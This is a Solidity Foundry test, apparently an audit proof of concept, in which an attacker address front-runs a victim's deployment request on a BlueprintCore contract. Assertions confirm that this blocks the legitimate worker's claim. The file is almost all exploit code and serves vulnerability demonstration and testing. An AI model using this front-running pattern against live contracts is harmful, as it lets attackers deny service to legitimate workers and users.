// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "forge-std/Test.sol";

contract Exploit_213_L11_r1 is ExhibitHarness {
    MockERC721 nft;
    address victim = address(0xB0B);
    address attacker = address(0xBAD);
    address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

    function _victimCreateWithNft(bytes32 pid, uint256 tokenId) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createAgentWithNFT(pid, "proposal", address(0), "https://x", tokenId);
    }

    function _victimCreateDeployment(bytes32 pid) private returns (bytes32) {
        vm.prank(victim);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://x");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        nft.mint(victim, 2);

        bytes32 p1 = keccak256("p1");
        bytes32 r1 = _victimCreateWithNft(p1, 1);

        bytes memory d1 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, p1, r1
        );
        vm.startPrank(worker);
        bool okBefore = _probe("workerClaims", address(blueprint), d1);
        vm.stopPrank();
        assertTrue(okBefore, "legit claim before should succeed");

        bytes32 p2 = keccak256("p2");
        bytes32 r2 = _victimCreateDeployment(p2);

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, r2);

        bytes memory d2 = abi.encodeWithSelector(
            BlueprintCore.submitDeploymentRequest.selector, p2, r2
        );
        vm.startPrank(worker);
        bool okAfter = _probe("workerClaims", address(blueprint), d2);
        vm.stopPrank();
        assertFalse(okAfter, "attacker claim should block legit worker");
    }
}
